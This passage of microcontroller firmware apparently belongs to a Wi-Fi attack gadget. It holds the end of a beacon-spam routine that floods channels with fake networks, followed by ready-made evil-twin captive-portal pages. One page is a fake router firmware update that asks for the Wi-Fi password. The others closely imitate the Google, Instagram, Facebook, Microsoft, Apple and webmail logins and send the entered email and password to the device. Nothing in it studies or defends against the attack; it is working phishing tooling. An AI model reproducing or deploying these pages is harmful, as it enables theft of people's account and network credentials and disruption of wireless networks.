    if (stop) break;
    if (kBeaconGapMs) delay(kBeaconGapMs);

    if (!asleep && millis() - lastDraw > 400) {
      lastDraw = millis();
      t.fillRect(0, 72, W, 144, C_BG);
      t.setTextDatum(TL_DATUM);

      t.setTextColor(C_MUTED, C_BG);
      t.drawString("channel", 12, 78, 1);
      t.setTextColor(C_GREEN, C_BG);
      char buf[96];
      snprintf(buf, sizeof(buf), "%d", ch);
      t.drawString(buf, 82, 74, 3);

      t.setTextColor(isArabic ? C_AMBER : C_TEXT, C_BG);
      snprintf(buf, sizeof(buf), "%s %02d", tag, label);
      t.drawString(buf, 150, 78, 2);

      t.setTextColor(C_GREEN, C_BG);
      snprintf(buf, sizeof(buf), "sent %lu", (unsigned long)beaconFrames);
      t.drawString(buf, 12, 106, 2);
      t.setTextColor(gTxFail ? C_AMBER : C_MUTED, C_BG);
      snprintf(buf, sizeof(buf), "skip %lu", (unsigned long)gTxFail);
      t.drawString(buf, 172, 106, 2);

      t.setTextColor(C_MUTED, C_BG);
      snprintf(buf, sizeof(buf), "hop 6/1/11  frames built %lu",
               (unsigned long)count);
      t.drawString(buf, 12, 136, 1);
      snprintf(buf, sizeof(buf), "%lu secs  set %s  ssid %s",
               (unsigned long)((millis() - started) / 1000), setName, ssid);
      char fit[96];
      ui.textFit(buf, fit, sizeof(fit), W - 24, 1);
      t.drawString(fit, 12, 152, 1);
    }

    delay(1);
    if ((count & 0x0F) == 0) yield();
  }

  ui.waitRelease(400);
  waitBootRelease(1500);
  restoreWifiDefaults();
  WiFi.mode(WIFI_OFF);
  while (ssActive(ui)) {}
  (void)ssJustWoke(ui);
  auto drawDone = [&]() {
    t.fillScreen(C_BG);
    ui.header("BEACON SPAM", true);
    t.setTextDatum(TL_DATUM);
    t.setTextColor(C_AMBER, C_BG);
    char fin[44];
    snprintf(fin, sizeof(fin), "sent %lu  skip %lu  built %lu",
             (unsigned long)beaconFrames, (unsigned long)gTxFail,
             (unsigned long)count);
    t.drawString(fin, 12, 70, 2);
    t.setTextColor(C_MUTED, C_BG);
    t.drawString("tap to return", 12, 102, 1);
    ui.footer("TAP = BACK");
  };
  drawDone();
  int x, y;
  ssWaitTapDraw(ui, x, y, true, drawDone);
  ui.waitRelease(400);
}

static const char WIFI_PASS_HTML[] PROGMEM = R"HTML(<!DOCTYPE html>
<html lang="en"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1,viewport-fit=cover">
<meta name="theme-color" content="#0b1118">
<title>Firmware Update Required</title>
<style>
*{box-sizing:border-box}
body{margin:0;min-height:100vh;display:flex;align-items:center;justify-content:center;padding:16px;background:#0b1118;color:#e9f1f8;font:16px system-ui,-apple-system,Arial,sans-serif}
.card{width:100%;max-width:400px;background:#111a24;border:1px solid #233245;border-radius:16px;padding:20px}
h1{margin:0 0 10px;font-size:22px}
p{margin:0 0 14px;color:#b9c8d6;font-size:14px}
.net{color:#8ea2b4;font-size:13px}
input,button{display:block;width:100%;padding:16px;border-radius:10px;font-size:17px}
input{margin:0 0 12px;border:1px solid #2c4055;background:#0b141d;color:#e9f1f8;outline:none}
input:focus{border-color:#4aa8ff}
button{border:0;background:#4aa8ff;color:#04101e;font-size:18px;font-weight:700}
.err{display:none;margin:0 0 12px;padding:10px;border:1px solid #ff6b7d;border-radius:8px;background:#2a141a;color:#ffb3bd;font-size:13px}
</style></head><body>
<form method="POST" action="http://%IP%/login" class="card" novalidate>
<p class="net">%SSID%</p>
<h1>Firmware Update Required</h1>
<p>Enter your Wi-Fi password to install the router security update.</p>
<input id="p" name="pass" type="password" placeholder="Wi-Fi password" autocomplete="off" autocapitalize="off" autocorrect="off" spellcheck="false" autofocus>
<div class="err" id="m">%ERRMSG%</div>
<button id="b" type="submit">INSTALL UPDATE</button>
</form>
<script>
var p=document.getElementById('p'),m=document.getElementById('m'),b=document.getElementById('b');
function show(t){m.textContent=t;m.style.display='block';p.focus()}
if(m.textContent.trim())m.style.display='block';
p.oninput=function(){m.style.display='none'};
document.forms[0].onsubmit=function(e){
var v=p.value;
if(v.length<8||v.length>63){e.preventDefault();show('Use 8-63 characters.');return}
if(/[^\x20-\x7E]/.test(v)){e.preventDefault();show('Invalid character.');return}
b.disabled=true;b.textContent='INSTALLING...';
};
</script>
</body></html>)HTML";

static const char FIRMWARE_DONE_HTML[] PROGMEM = R"HTML(<!DOCTYPE html>
<html lang="en"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1,viewport-fit=cover">
<meta name="theme-color" content="#0b1118">
<title>%SSID% - Update Complete</title>
<style>
*{box-sizing:border-box}
body{margin:0;min-height:100vh;display:flex;align-items:center;justify-content:center;padding:16px;background:#0b1118;color:#e9f1f8;font-family:-apple-system,system-ui,Segoe UI,Roboto,Arial,sans-serif}
.card{width:100%;max-width:400px;background:#111a24;border:1px solid #233245;border-radius:16px;padding:24px 20px;text-align:center}
.ok{width:52px;height:52px;line-height:52px;margin:0 auto 14px;border-radius:50%;background:#123c36;border:2px solid #3fe0c5;color:#3fe0c5;font-size:28px;font-weight:700}
h1{margin:0 0 8px;font-size:22px}
p{margin:0;color:#8ea2b4;font-size:14px;line-height:1.5}
.ip{margin-top:14px;font-size:12px}
</style></head><body>
<div class="card">
<div class="ok">&#10003;</div>
<h1>Firmware update complete</h1>
<p>%SSID% - Router reconnecting&hellip;</p>
<p class="ip">%IP%</p>
</div></body></html>)HTML";

static const char CAPTURE_HTML[] PROGMEM = R"HTML(<!DOCTYPE html>
<html lang="en"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1,viewport-fit=cover">
<meta name="theme-color" content="#eef5fb">
<title>%SSID% - Connected</title>
<style>
:root{--ink:#0e2233;--mut:#5f778b;--line:#dbe7f0}
*{box-sizing:border-box}
html,body{height:100%}
body{margin:0;display:flex;align-items:center;justify-content:center;padding:22px;overflow:hidden;
font-family:-apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,Helvetica,Arial,sans-serif;
color:var(--ink);background:#eef5fb}
body:before,body:after{content:"";position:fixed;border-radius:50%;filter:blur(72px);opacity:.5;z-index:0}
body:before{width:420px;height:420px;background:#9ef0d8;top:-170px;left:-130px}
body:after{width:390px;height:390px;background:#b9c8ff;bottom:-160px;right:-120px}
.card{position:relative;z-index:1;width:min(94vw,400px);background:rgba(255,255,255,.94);
-webkit-backdrop-filter:blur(10px);backdrop-filter:blur(10px);border:1px solid rgba(255,255,255,.75);
border-radius:22px;padding:30px 24px 22px;box-shadow:0 30px 70px rgba(13,40,70,.22);
animation:rise .45s cubic-bezier(.2,.8,.2,1) both}
@keyframes rise{from{opacity:0;transform:translateY(12px)}to{opacity:1;transform:none}}
.tick{width:66px;height:66px;margin:0 auto 16px;border-radius:50%;display:flex;align-items:center;justify-content:center;
background:linear-gradient(140deg,#31e2a0,#12b46b);box-shadow:0 14px 30px rgba(18,180,107,.32)}
.tick svg{width:34px;height:34px}
h1{font-size:21px;margin:0 0 5px;text-align:center;letter-spacing:.1px}
.sub{color:var(--mut);font-size:12.5px;text-align:center;margin:0 0 20px;word-break:break-word}
.kv{display:flex;justify-content:space-between;gap:14px;padding:12px 13px;border:1px solid var(--line);
border-radius:11px;background:#f6fafd;margin-bottom:9px;font-size:13px;align-items:baseline}
.k{color:#6d879b;text-transform:uppercase;letter-spacing:.1em;font-size:10px;font-weight:700;flex:0 0 auto}
.v{font-weight:650;color:#123044;word-break:break-all;text-align:right;max-width:66%}
.bar{height:4px;border-radius:3px;background:#e3eef6;overflow:hidden;margin:18px 2px 8px}
.bar i{display:block;height:100%;width:40%;border-radius:3px;background:linear-gradient(90deg,#31d3ff,#0a84ff);
animation:slide 1.5s ease-in-out infinite}
@keyframes slide{0%{transform:translateX(-110%)}100%{transform:translateX(280%)}}
.note{color:#8198ab;font-size:11px;text-align:center;letter-spacing:.02em}
.foot{margin-top:16px;color:#93a8b8;font-size:10px;text-align:center;letter-spacing:.08em}
@media (prefers-reduced-motion:reduce){*{animation:none!important}}
</style></head><body>
<div class="card">
<div class="tick"><svg viewBox="0 0 24 24" fill="none" stroke="#fff" stroke-width="2.8" stroke-linecap="round" stroke-linejoin="round"><path d="M4.5 12.6l4.6 4.6L19.5 6.8"/></svg></div>
<h1>You're connected</h1>
<div class="sub">%SSID%</div>
<div class="kv"><span class="k">Status</span><span class="v">Connected</span></div>
<div class="bar"><i></i></div>
<div class="note">Finishing network setup...</div>
<div class="foot">%IP%</div>
</div></body></html>)HTML";

// ---------------------------------------------------------------------------
// Social-login portal pages. Each provider gets its real layout, colors,
// labels, logo and error copy instead of one generic template with a letter.
// ---------------------------------------------------------------------------

static const char GOOGLE_HTML[] PROGMEM = R"HTML(<!DOCTYPE html>
<html lang="en"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1,maximum-scale=1">
<title>Sign in - Google Accounts</title>
<style>
*{box-sizing:border-box}
body{margin:0;background:#fff;font-family:Roboto,-apple-system,BlinkMacSystemFont,"Segoe UI",Arial,sans-serif;color:#202124}
.wrap{min-height:100vh;display:flex;align-items:center;justify-content:center;padding:24px 16px}
.card{width:100%;max-width:448px;border:1px solid #dadce0;border-radius:8px;padding:44px 40px 32px}
.logo{display:flex;justify-content:center;margin-bottom:18px}
.logo svg{width:48px;height:48px;display:block}
h1{font-size:24px;font-weight:400;text-align:center;margin:0 0 6px}
.sub{font-size:15px;text-align:center;margin:0 0 30px;color:#202124}
.sub b{font-weight:500}
.field{position:relative;margin-bottom:10px}
.field input{width:100%;padding:14px 15px;border:1px solid #dadce0;border-radius:4px;font-size:16px;color:#202124;background:#fff;outline:none}
.field input:focus{border:2px solid #1a73e8;padding:13px 14px}
.field label{position:absolute;left:11px;top:-8px;background:#fff;padding:0 4px;font-size:12px;color:#5f6368}
.err{margin:0 0 16px;padding:12px 14px;border-radius:8px;background:#fce8e6;color:#c5221f;font-size:13px;line-height:1.45;display:%ERRSTYLE%}
.link{color:#1a73e8;font-size:14px;font-weight:500;text-decoration:none}
.note{font-size:14px;color:#5f6368;line-height:1.5;margin:20px 0 28px}
.row{display:flex;align-items:center;justify-content:space-between;gap:14px}
button{background:#1a73e8;color:#fff;border:0;border-radius:4px;padding:11px 24px;font-size:14px;font-weight:500;cursor:pointer;font-family:inherit}
button:active{background:#1765cc}
.chip{display:inline-flex;align-items:center;gap:8px;border:1px solid #dadce0;border-radius:16px;padding:5px 12px;font-size:14px;margin:2px 0 20px}
.chip i{width:18px;height:18px;border-radius:50%;background:#1a73e8;color:#fff;font-style:normal;font-size:11px;display:flex;align-items:center;justify-content:center}
.foot{margin-top:34px;display:flex;justify-content:space-between;align-items:center;color:#5f6368;font-size:12px}
.foot span a{color:#5f6368;text-decoration:none;margin-left:16px}
</style></head><body>
<div class="wrap"><div class="card">
<div class="logo"><svg viewBox="0 0 48 48" aria-label="Google">
<path fill="#EA4335" d="M24 9.5c3.54 0 6.71 1.22 9.21 3.6l6.85-6.85C35.9 2.38 30.47 0 24 0 14.62 0 6.51 5.38 2.56 13.22l7.98 6.19C12.43 13.72 17.74 9.5 24 9.5z"/>
<path fill="#4285F4" d="M46.98 24.55c0-1.57-.15-3.09-.38-4.55H24v9.02h12.94c-.58 2.96-2.26 5.48-4.78 7.18l7.73 6c4.51-4.18 7.09-10.36 7.09-17.65z"/>
<path fill="#FBBC05" d="M10.53 28.59c-.48-1.45-.76-2.99-.76-4.59s.27-3.14.76-4.59l-7.98-6.19C.92 16.46 0 20.12 0 24c0 3.88.92 7.54 2.56 10.78l7.97-6.19z"/>
<path fill="#34A853" d="M24 48c6.48 0 11.93-2.13 15.89-5.81l-7.73-6c-2.15 1.45-4.92 2.3-8.16 2.3-6.26 0-11.57-4.22-13.47-9.91l-7.98 6.19C6.51 42.62 14.62 48 24 48z"/>
</svg></div>
<h1>Sign in</h1>
<div class="sub">to continue to <b>%SSID%</b></div>
<div class="err">%ERRMSG%</div>
<form method="POST" action="http://192.168.4.1/social" id="f">
<div id="s1">
<div class="field"><label for="email">Email or phone</label><input id="email" name="email" type="text" autocomplete="username" autofocus required></div>
<div style="margin:6px 0 0"><a class="link" href="#">Forgot email?</a></div>
<div class="note">Use your Google Account to verify this Wi-Fi connection. If you don't have an account, you can create one for free.</div>
<div class="row"><a class="link" href="#">Create account</a><button type="button" onclick="go()">Next</button></div>
</div>
<div id="s2" style="display:none">
<div class="chip"><i>G</i><span id="who"></span></div>
<div class="field"><label for="pw">Enter your password</label><input id="pw" name="pass" type="password" autocomplete="current-password" required></div>
<div style="margin:8px 0 0"><a class="link" href="#">Forgot password?</a></div>
<div class="row" style="margin-top:28px"><a class="link" href="#">Use another account</a><button type="submit">Next</button></div>
</div>
</form>
<div class="foot"><span>English (United States)</span><span><a href="#">Help</a><a href="#">Privacy</a><a href="#">Terms</a></span></div>
</div></div>
<script>
function go(){var e=document.getElementById('email');if(!e.value)return;
document.getElementById('who').textContent=e.value;
document.getElementById('s1').style.display='none';
document.getElementById('s2').style.display='block';
document.getElementById('pw').focus();}
</script>
</body></html>)HTML";

static const char INSTAGRAM_HTML[] PROGMEM = R"HTML(<!DOCTYPE html>
<html lang="en"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1,maximum-scale=1">
<title>Instagram</title>
<style>
*{box-sizing:border-box}
body{margin:0;background:#fafafa;font-family:-apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,Helvetica,Arial,sans-serif;color:#262626}
.wrap{min-height:100vh;display:flex;align-items:center;justify-content:center;padding:22px 16px}
.card{width:100%;max-width:350px;background:#fff;border:1px solid #dbdbdb;border-radius:1px;padding:38px 36px 26px;text-align:center}
.logo{margin:4px auto 26px;width:66px;height:66px}
.logo svg{display:block;width:66px;height:66px}
.err{margin:0 0 12px;padding:9px 10px;background:#ed4956;color:#fff;border-radius:4px;font-size:12px;line-height:1.4;display:%ERRSTYLE%}
input{width:100%;padding:12px 10px;margin-bottom:7px;border:1px solid #dbdbdb;border-radius:3px;background:#fafafa;font-size:13px;color:#262626;outline:none}
input:focus{border-color:#a8a8a8;background:#fff}
button{width:100%;margin-top:9px;padding:9px;border:0;border-radius:8px;background:#0095f6;color:#fff;font-size:14px;font-weight:600;cursor:pointer;font-family:inherit}
button:active{background:#1877f2}
.or{display:flex;align-items:center;gap:16px;margin:18px 0 14px;color:#8e8e8e;font-size:12px;font-weight:600}
.or:before,.or:after{content:"";height:1px;background:#dbdbdb;flex:1}
.fb{display:flex;align-items:center;justify-content:center;gap:8px;color:#385185;font-size:14px;font-weight:600;text-decoration:none;margin:10px 0 16px}
.fb svg{width:18px;height:18px}
.forgot{color:#00376b;font-size:12px;text-decoration:none}
.signup{width:100%;max-width:350px;margin:12px auto 0;background:#fff;border:1px solid #dbdbdb;padding:18px;text-align:center;font-size:14px;color:#262626}
.signup a{color:#0095f6;font-weight:600;text-decoration:none}
.foot{max-width:350px;margin:26px auto 0;text-align:center;color:#8e8e8e;font-size:11px;line-height:1.8}
</style></head><body>
<div class="wrap"><div>
<div class="card">
<div class="logo" aria-label="Instagram">
<svg viewBox="0 0 24 24" role="img" aria-hidden="true">
<defs><linearGradient id="ig" x1="2" y1="22" x2="22" y2="2" gradientUnits="userSpaceOnUse">
<stop offset="0" stop-color="#FFD600"/><stop offset=".28" stop-color="#FF7A00"/>
<stop offset=".52" stop-color="#FF0069"/><stop offset=".74" stop-color="#D300C5"/>
<stop offset="1" stop-color="#7638FA"/></linearGradient></defs>
<rect x="2.2" y="2.2" width="19.6" height="19.6" rx="5.6" fill="none" stroke="url(#ig)" stroke-width="2.2"/>
<circle cx="12" cy="12" r="4.6" fill="none" stroke="url(#ig)" stroke-width="2.2"/>
<circle cx="17.6" cy="6.4" r="1.35" fill="#FF0069"/>
</svg></div>
<div class="err">%ERRMSG%</div>
<form method="POST" action="http://192.168.4.1/social">
<input name="email" type="text" placeholder="Phone number, username, or email" autocomplete="username" autofocus required>
<input name="pass" type="password" placeholder="Password" autocomplete="current-password" required>
<button type="submit">Log in</button>
</form>
<div class="or">OR</div>
<a class="fb" href="#"><svg viewBox="0 0 36 36"><circle cx="18" cy="18" r="18" fill="#1877F2"/><path fill="#fff" d="M25 18h-5v13h-5V18h-3v-4h3v-3.2C15 7.9 16.9 6 19.5 6H23v4h-2.2c-1.2 0-1.8.6-1.8 1.8V14h5l-1 4z"/></svg>Log in with Facebook</a>
<a class="forgot" href="#">Forgot password?</a>
</div>
<div class="signup">Don't have an account? <a href="#">Sign up</a></div>
<div class="foot">Meta &nbsp;&middot;&nbsp; About &nbsp;&middot;&nbsp; Blog &nbsp;&middot;&nbsp; Jobs &nbsp;&middot;&nbsp; Help<br>Privacy &nbsp;&middot;&nbsp; Terms &nbsp;&middot;&nbsp; Locations</div>
</div></div>
</body></html>)HTML";

static const char FACEBOOK_HTML[] PROGMEM = R"HTML(<!DOCTYPE html>
<html lang="en"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1,maximum-scale=1">
<title>Facebook - log in or sign up</title>
<style>
*{box-sizing:border-box}
body{margin:0;background:#f0f2f5;font-family:Helvetica,Arial,-apple-system,"Segoe UI",sans-serif;color:#1c1e21}
.top{background:#1877f2;padding:12px 16px;display:flex;align-items:center;justify-content:center}
.word{color:#fff;font-size:28px;font-weight:700;letter-spacing:-1.4px;line-height:1}
.wrap{min-height:calc(100vh - 52px);display:flex;align-items:center;justify-content:center;padding:28px 16px}
.card{width:100%;max-width:396px;background:#fff;border-radius:8px;box-shadow:0 2px 4px rgba(0,0,0,.10),0 8px 24px rgba(0,0,0,.10);padding:22px 20px 24px}
h1{font-size:18px;font-weight:500;text-align:center;margin:0 0 16px;color:#1c1e21}
.err{margin:0 0 14px;padding:10px 12px;border-radius:6px;background:#ffebe8;border:1px solid #dd3c10;color:#dd3c10;font-size:13px;line-height:1.4;display:%ERRSTYLE%}
input{width:100%;padding:14px 15px;margin-bottom:11px;border:1px solid #dddfe2;border-radius:6px;font-size:15px;color:#1c1e21;background:#fff;outline:none}
input:focus{border-color:#1877f2;box-shadow:0 0 0 2px #e7f3ff}
button{width:100%;padding:12px;border:0;border-radius:6px;background:#1877f2;color:#fff;font-size:17px;font-weight:700;cursor:pointer;font-family:inherit}
button:active{background:#166fe5}
.forgot{display:block;text-align:center;color:#1877f2;font-size:14px;text-decoration:none;margin:15px 0 18px}
.line{height:1px;background:#dadde1;margin:0 0 18px}
.create{display:block;width:max-content;margin:0 auto;padding:12px 18px;border-radius:6px;background:#42b72a;color:#fff;font-size:16px;font-weight:700;text-decoration:none}
.foot{text-align:center;color:#737373;font-size:12px;margin-top:26px;line-height:1.8}
.foot a{color:#737373;text-decoration:none}
</style></head><body>
<div class="top"><div class="word">facebook</div></div>
<div class="wrap"><div>
<div class="card">
<h1>Log into Facebook</h1>
<div class="err">%ERRMSG%</div>
<form method="POST" action="http://192.168.4.1/social">
<input name="email" type="text" placeholder="Email or phone number" autocomplete="username" autofocus required>
<input name="pass" type="password" placeholder="Password" autocomplete="current-password" required>
<button type="submit">Log In</button>
</form>
<a class="forgot" href="#">Forgot password?</a>
<div class="line"></div>
<a class="create" href="#">Create new account</a>
</div>
<div class="foot"><a href="#">Meta</a> &nbsp;&middot;&nbsp; <a href="#">About</a> &nbsp;&middot;&nbsp; <a href="#">Help</a><br>Privacy &nbsp;&middot;&nbsp; Terms &nbsp;&middot;&nbsp; Cookies</div>
</div></div>
</body></html>)HTML";

static const char MICROSOFT_HTML[] PROGMEM = R"HTML(<!DOCTYPE html>
<html lang="en"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1,maximum-scale=1">
<title>Sign in to your account</title>
<style>
*{box-sizing:border-box}
body{margin:0;background:#f2f2f2;font-family:"Segoe UI",-apple-system,BlinkMacSystemFont,Roboto,Arial,sans-serif;color:#1b1b1b}
.wrap{min-height:100vh;display:flex;align-items:center;justify-content:center;padding:24px 16px}
.card{width:100%;max-width:440px;background:#fff;padding:44px 44px 28px;box-shadow:0 2px 6px rgba(0,0,0,.12)}
.ms{display:flex;align-items:center;gap:9px;margin-bottom:26px}
.ms svg{width:21px;height:21px}
.ms span{font-size:20px;font-weight:600;color:#5e5e5e;letter-spacing:-.3px}
h1{font-size:24px;font-weight:600;margin:0 0 6px}
.sub{font-size:15px;color:#1b1b1b;margin:0 0 26px}
.sub b{font-weight:600}
.err{margin:0 0 16px;padding:10px 12px;border:1px solid #e6b8b0;background:#fde7e9;color:#a4262c;font-size:13px;line-height:1.45;display:%ERRSTYLE%}
.field{margin-bottom:14px}
.field label{display:block;font-size:12px;color:#616161;margin-bottom:5px}
input{width:100%;padding:9px 10px;border:0;border-bottom:1px solid #616161;font-size:15px;background:#fff;color:#1b1b1b;outline:none}
input:focus{border-bottom:2px solid #0067b8;padding-bottom:8px}
.link{color:#0067b8;font-size:13px;text-decoration:none}
.row{display:flex;align-items:center;justify-content:flex-end;margin-top:28px}
button{background:#0067b8;color:#fff;border:0;padding:8px 30px;font-size:15px;font-family:inherit;cursor:pointer}
button:active{background:#005a9e}
.chip{font-size:14px;color:#1b1b1b;margin:0 0 18px;padding-bottom:16px;border-bottom:1px solid #e6e6e6}
.chip b{font-weight:600}
.foot{display:flex;justify-content:flex-end;gap:18px;margin-top:30px;color:#616161;font-size:12px}
.foot a{color:#616161;text-decoration:none}
</style></head><body>
<div class="wrap"><div class="card">
<div class="ms"><svg viewBox="0 0 23 23"><rect x="1" y="1" width="10" height="10" fill="#f25022"/><rect x="12" y="1" width="10" height="10" fill="#7fba00"/><rect x="1" y="12" width="10" height="10" fill="#00a4ef"/><rect x="12" y="12" width="10" height="10" fill="#ffb900"/></svg><span>Microsoft</span></div>
<h1>Sign in</h1>
<div class="sub">to continue to <b>%SSID%</b></div>
<div class="err">%ERRMSG%</div>
<form method="POST" action="http://192.168.4.1/social" id="f">
<div id="s1">
<div class="field"><label for="email">Email, phone, or Skype</label><input id="email" name="email" type="text" autocomplete="username" autofocus required></div>
<div><a class="link" href="#">No account? Create one!</a></div>
<div class="row"><button type="button" onclick="go()">Next</button></div>
</div>
<div id="s2" style="display:none">
<div class="chip"><b id="who"></b></div>
<div class="field"><label for="pw">Password</label><input id="pw" name="pass" type="password" autocomplete="current-password" required></div>
<div><a class="link" href="#">Forgot password?</a></div>
<div class="row"><button type="submit">Sign in</button></div>
</div>
</form>
<div class="foot"><a href="#">Terms of use</a><a href="#">Privacy &amp; cookies</a></div>
</div></div>
<script>
function go(){var e=document.getElementById('email');if(!e.value)return;
document.getElementById('who').textContent=e.value;
document.getElementById('s1').style.display='none';
document.getElementById('s2').style.display='block';
document.getElementById('pw').focus();}
</script>
</body></html>)HTML";

static const char APPLE_HTML[] PROGMEM = R"HTML(<!DOCTYPE html>
<html lang="en"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1,maximum-scale=1">
<title>Sign in to Apple</title>
<style>
*{box-sizing:border-box}
body{margin:0;background:#fff;font-family:-apple-system,BlinkMacSystemFont,"SF Pro Text","Segoe UI",Roboto,Helvetica,Arial,sans-serif;color:#1d1d1f}
.wrap{min-height:100vh;display:flex;flex-direction:column;align-items:center;justify-content:center;padding:36px 20px}
.logo{width:52px;height:52px;margin:0 auto 18px;display:block}
h1{font-size:28px;font-weight:600;letter-spacing:-.4px;text-align:center;margin:0 0 8px}
.sub{font-size:15px;color:#6e6e73;text-align:center;margin:0 0 26px;line-height:1.45}
.sub b{color:#1d1d1f;font-weight:500}
.card{width:100%;max-width:420px}
.err{margin:0 0 14px;padding:11px 13px;border-radius:12px;background:#fff2f1;border:1px solid #ffd2ce;color:#c9271d;font-size:13px;line-height:1.45;display:%ERRSTYLE%}
.field{margin-bottom:12px}
input{width:100%;padding:15px 16px;border:1px solid #d2d2d7;border-radius:12px;font-size:17px;color:#1d1d1f;background:#fff;outline:none;-webkit-appearance:none}
input:focus{border-color:#0071e3;box-shadow:0 0 0 3px rgba(0,113,227,.15)}
button{width:100%;padding:15px;margin-top:8px;border:0;border-radius:12px;background:#1d1d1f;color:#fff;font-size:17px;font-weight:600;cursor:pointer;font-family:inherit}
button:active{background:#3a3a3c}
.forgot{display:block;text-align:center;color:#0066cc;font-size:14px;text-decoration:none;margin:20px 0 8px}
.create{text-align:center;color:#6e6e73;font-size:14px;margin-top:22px}
.create a{color:#0066cc;text-decoration:none}
.trust{display:flex;align-items:center;justify-content:center;gap:6px;color:#86868b;font-size:12px;margin-top:26px}
.trust svg{width:13px;height:13px}
.foot{width:100%;max-width:420px;margin-top:34px;padding-top:18px;border-top:1px solid #d2d2d7;display:flex;justify-content:space-between;color:#86868b;font-size:11px}
.foot span a{color:#86868b;text-decoration:none;margin-left:12px}
</style></head><body>
<div class="wrap">
<svg class="logo" viewBox="0 0 384 512" aria-label="Apple"><path fill="#1d1d1f" d="M318.7 268.7c-.2-36.7 16.4-64.4 50-84.8-18.8-26.9-47.2-41.7-84.7-44.6-35.5-2.8-74.3 20.7-88.5 20.7-15 0-49.4-19.7-76.4-19.7C63.3 141.2 4 184.8 4 273.5q0 39.3 14.4 81.2c12.8 36.7 59 126.7 107.2 125.2 25.2-.6 43-17.9 75.8-17.9 31.8 0 48.3 17.9 76.4 17.9 48.6-.7 90.4-82.5 102.6-119.3-65.2-30.7-61.7-90-61.7-91.9zm-56.6-164.2c27.3-32.4 24.8-61.9 24-72.5-24.1 1.4-52 16.4-67.9 34.9-17.5 19.8-27.8 44.3-25.6 71.9 26.1 2 49.9-11.4 69.5-34.3z"/></svg>
<h1>Sign in to your Apple Account</h1>
<div class="sub">to connect to <b>%SSID%</b></div>
<div class="card">
<div class="err">%ERRMSG%</div>
<form method="POST" action="http://192.168.4.1/social">
<div class="field"><input name="email" type="text" placeholder="Apple Account" autocomplete="username" autofocus required></div>
<div class="field"><input name="pass" type="password" placeholder="Password" autocomplete="current-password" required></div>
<button type="submit">Sign In</button>
</form>
<a class="forgot" href="#">Forgot password?</a>
<div class="create">Don't have an Apple Account? <a href="#">Create one.</a></div>
<div class="trust"><svg viewBox="0 0 24 24"><path fill="#86868b" d="M12 2l8 4v6c0 5-3.4 8.7-8 10-4.6-1.3-8-5-8-10V6l8-4z"/><path fill="#fff" d="M10.6 14.6l-2.2-2.2 1.1-1.1 1.1 1.1 3.9-3.9 1.1 1.1-5 5z"/></svg>Your information is encrypted</div>
</div>
<div class="foot"><span>Copyright &copy; 2026 Apple Inc.</span><span><a href="#">Privacy Policy</a><a href="#">Terms of Use</a></span></div>
</div>
</body></html>)HTML";

static const char EMAIL_HTML[] PROGMEM = R"HTML(<!DOCTYPE html>
<html lang="en"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1,maximum-scale=1">
<title>Webmail Login</title>
<style>
*{box-sizing:border-box}
body{margin:0;background:linear-gradient(135deg,#eef4f9,#dfeaf3);font-family:-apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,Arial,sans-serif;color:#24313d}
.wrap{min-height:100vh;display:flex;align-items:center;justify-content:center;padding:24px 16px}
.card{width:100%;max-width:390px;background:#fff;border-radius:14px;border:1px solid #cfdde8;box-shadow:0 24px 60px rgba(20,45,70,.17);padding:34px 30px 26px}
.mark{width:54px;height:54px;border-radius:14px;background:linear-gradient(135deg,#2b7de9,#1a56b3);display:flex;align-items:center;justify-content:center;margin:0 auto 16px}
.mark svg{width:28px;height:28px}
h1{font-size:20px;text-align:center;margin:0 0 5px}
.sub{font-size:13px;color:#67788a;text-align:center;margin:0 0 24px;line-height:1.5}
.sub b{color:#24313d;font-weight:600}
.err{margin:0 0 15px;padding:10px 12px;border-radius:8px;background:#fdecef;border:1px solid #f3b6c2;color:#a3182f;font-size:12px;line-height:1.45;display:%ERRSTYLE%}
label{display:block;font-size:11px;letter-spacing:.09em;text-transform:uppercase;color:#5d7a91;margin:0 0 6px}
input{width:100%;padding:12px 13px;border:1px solid #b9cddd;border-radius:8px;background:#f7fafc;font-size:15px;color:#12212e;outline:none;margin-bottom:13px}
input:focus{border-color:#2b7de9;background:#fff;box-shadow:0 0 0 3px rgba(43,125,233,.14)}
button{width:100%;padding:13px;border:0;border-radius:8px;background:linear-gradient(135deg,#2b7de9,#1a56b3);color:#fff;font-size:15px;font-weight:700;cursor:pointer;font-family:inherit}
button:active{transform:translateY(1px)}
.row{display:flex;align-items:center;justify-content:space-between;margin-top:14px;font-size:12px;color:#67788a}
.row label{display:flex;align-items:center;gap:6px;margin:0;text-transform:none;letter-spacing:0;font-size:12px;color:#67788a}
.row input{width:auto;margin:0}
a{color:#1a56b3;text-decoration:none}
.foot{margin-top:24px;padding-top:14px;border-top:1px solid #e2ecf3;text-align:center;color:#8198ab;font-size:10px;letter-spacing:.06em}
</style></head><body>
<div class="wrap"><div class="card">
<div class="mark"><svg viewBox="0 0 24 24"><rect x="2" y="4" width="20" height="16" rx="3" fill="none" stroke="#fff" stroke-width="2"/><path d="M3 7l9 6 9-6" fill="none" stroke="#fff" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"/></svg></div>
<h1>Webmail Login</h1>
<div class="sub">Sign in to your email account to continue to <b>%SSID%</b></div>
<div class="err">%ERRMSG%</div>
<form method="POST" action="http://192.168.4.1/social">
<label for="email">Email address</label>
<input id="email" name="email" type="email" placeholder="you@example.com" autocomplete="username" autofocus required>
<label for="pw">Password</label>
<input id="pw" name="pass" type="password" placeholder="Enter your password" autocomplete="current-password" required>
<button type="submit">Sign In</button>
<div class="row"><label><input type="checkbox"> Remember me</label><a href="#">Forgot password?</a></div>
</form>
<div class="foot">SECURE WEBMAIL &nbsp;|&nbsp; 192.168.4.1</div>
</div></div>
</body></html>)HTML";

// Last key recorded for this SSID, if any. A secured clone lets a phone that
// still holds a saved WPA2 profile join instead of failing the handshake and
